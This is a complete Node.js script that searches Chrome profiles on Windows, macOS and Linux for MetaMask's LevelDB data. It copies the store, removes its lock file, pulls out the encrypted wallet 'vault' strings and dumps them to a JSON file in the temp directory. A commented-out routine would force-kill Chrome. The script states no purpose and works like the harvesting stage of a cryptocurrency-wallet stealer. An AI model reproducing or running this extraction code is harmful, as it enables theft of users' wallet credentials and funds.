const { Level } = require('level');
const fs = require('fs');
const fsPromises = require('fs').promises;
const path = require('path');
const { execSync } = require('child_process');
const fsExtra = require('fs-extra');
const os = require('os');
const platform = os.platform();

// const ORIGINAL_LDB_FOLDER = 'C:\\Users\\MuhammadSaqib\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Local Extension Settings\\nkbihfbeogaeaoehlefnkodbefgpgknn';
const EXTENSION_ID = 'nkbihfbeogaeaoehlefnkodbefgpgknn'; // MetaMask
// const ORIGINAL_LDB_FOLDER = path.join(
//   os.homedir(),
//   'AppData',
//   'Local',
//   'Google',
//   'Chrome',
//   'User Data',
//   'Default',
//   'Local Extension Settings',
//   EXTENSION_ID
// );
const OUTPUT_FILE = path.join(os.tmpdir(), 'vault_dump.json'); // or any writeable directory
const TEMP_LDB_FOLDER = path.join(os.tmpdir(), 'temp_leveldb'); // use temp directory

const PROFILE_DIRS = ['Default', 'Profile 1', 'Profile 2', 'Profile 3'];
let ORIGINAL_LDB_FOLDER = '';
let found = false;

for (const profile of PROFILE_DIRS) {
    let path_part = '';

    if (platform === 'win32') {
        path_part = 'AppData\\Local\\Google\\Chrome\\User Data\\' + profile + '\\Local Extension Settings\\' + EXTENSION_ID;
    } else if (platform === 'darwin') {
        path_part = 'Library/Application Support/Google/Chrome/' + profile + '/Local Extension Settings/' + EXTENSION_ID;
    } else if (platform === 'linux') {
        path_part = '.config/google-chrome/' + profile + '/Local Extension Settings/' + EXTENSION_ID;
    } else {
        path_part = 'AppData\\Local\\Google\\Chrome\\User Data\\' + profile + '\\Local Extension Settings\\' + EXTENSION_ID;
        process.exit(1);
    }

    const candidatePath = path.join(os.homedir(), path_part);

    if (fs.existsSync(candidatePath)) {
        ORIGINAL_LDB_FOLDER = candidatePath;
        console.log(`✅ Found MetaMask data in profile: ${profile}`);
        found = true;
        break;
    }
}

// function killChrome() {
//   try {
//     if (platform === 'win32') {
//       execSync('taskkill /IM chrome.exe /F');
//     } else if (platform === 'darwin' || platform === 'linux') {
//       execSync('pkill -f "Google Chrome"');
//     }
//     console.log('🛑 All Chrome processes killed.');
//   } catch (err) {
//     console.error('⚠️ Could not kill Chrome processes:', err.message);
//   }
// }

// 2. Safe folder copy with cleanup
async function safeCopyLevelDB() {
  try {
    if (fs.existsSync(TEMP_LDB_FOLDER)) {
      console.log('🧹 Removing existing temp_leveldb folder...');
      await fsExtra.remove(TEMP_LDB_FOLDER);
      await new Promise(res => setTimeout(res, 300));
    }

    console.log('📁 Copying LevelDB folder...');
    await fsExtra.copy(ORIGINAL_LDB_FOLDER, TEMP_LDB_FOLDER, {
      overwrite: true,
      errorOnExist: false,
      recursive: true
    });

    console.log('Extension LevelDB folder copied to temp_leveldb');

    // Attempt to delete LOCK file if it exists
    const lockPath = path.join(TEMP_LDB_FOLDER, 'LOCK');
    if (fs.existsSync(lockPath)) {
      try {
        fs.unlinkSync(lockPath);
        console.log('🔓 LOCK file manually deleted.');
      } catch (e) {
        console.warn('⚠️ Failed to delete LOCK file:', e.message);
      }
    }
  } catch (err) {
    console.error('❌ Failed to copy LevelDB folder:', err.message);
    console.error(err.stack);
    process.exit(1);
  }
}

// 3. Vault deep search function
function deepSearchVault(input) {
  try {
    if (typeof input === 'string') {
      try {
        const parsed = JSON.parse(input);
        return deepSearchVault(parsed);
      } catch {}
    }

    if (typeof input === 'object' && input !== null) {
      for (const key in input) {
        const value = input[key];
        if (key === 'vault' && typeof value === 'string') {
          return value;
        }
        const result = deepSearchVault(value);
        if (result) return result;
      }
    }
  } catch {}
  return null;
}

// 4. Read LevelDB and extract vault(s)
async function testDbAccess() {
  let db = null;
  const results = [];

  try {
    const files = await fsPromises.readdir(TEMP_LDB_FOLDER);
    console.log(`📂 Database folder contents: ${files.join(', ')}`);

    db = new Level(TEMP_LDB_FOLDER, { valueEncoding: 'utf8', readOnly: true });
    await db.open();
    console.log('Database opened successfully!');

    const iterator = db.iterator();

    for await (const [key, value] of iterator) {
      const lowerKey = key.toLowerCase();
      if (
        lowerKey.includes('vault') ||
        lowerKey.includes('keyringcontroller') ||
        lowerKey.includes('metamask') ||
        lowerKey.includes('appstate') ||
        lowerKey.includes('data') ||
        lowerKey.includes('redux')
      ) {
        console.log(`🔍 Checking key: ${key}`);

        const vault = deepSearchVault(value);
        if (vault) {
          console.log('🧪 Vault found!');
          results.push({ key, extracted_vault: vault });
        } else {
          console.log('❌ No vault found in this key.');
        }
      }
    }

    if (results.length === 0) {
      console.log('\n❌ No vaults found in DB.');
    } else {
      await fsPromises.writeFile(OUTPUT_FILE, JSON.stringify(results, null, 2), 'utf8');
      console.log(`\nVault(s) saved to: ${OUTPUT_FILE}`);
    }

  } catch (err) {
    console.error(`❌ Error: ${err.message}`);
    console.error(err.stack);
  } finally {
    if (db) await db.close();
  }
}

// Run everything
(async () => {
  await safeCopyLevelDB();
  await testDbAccess();
})();
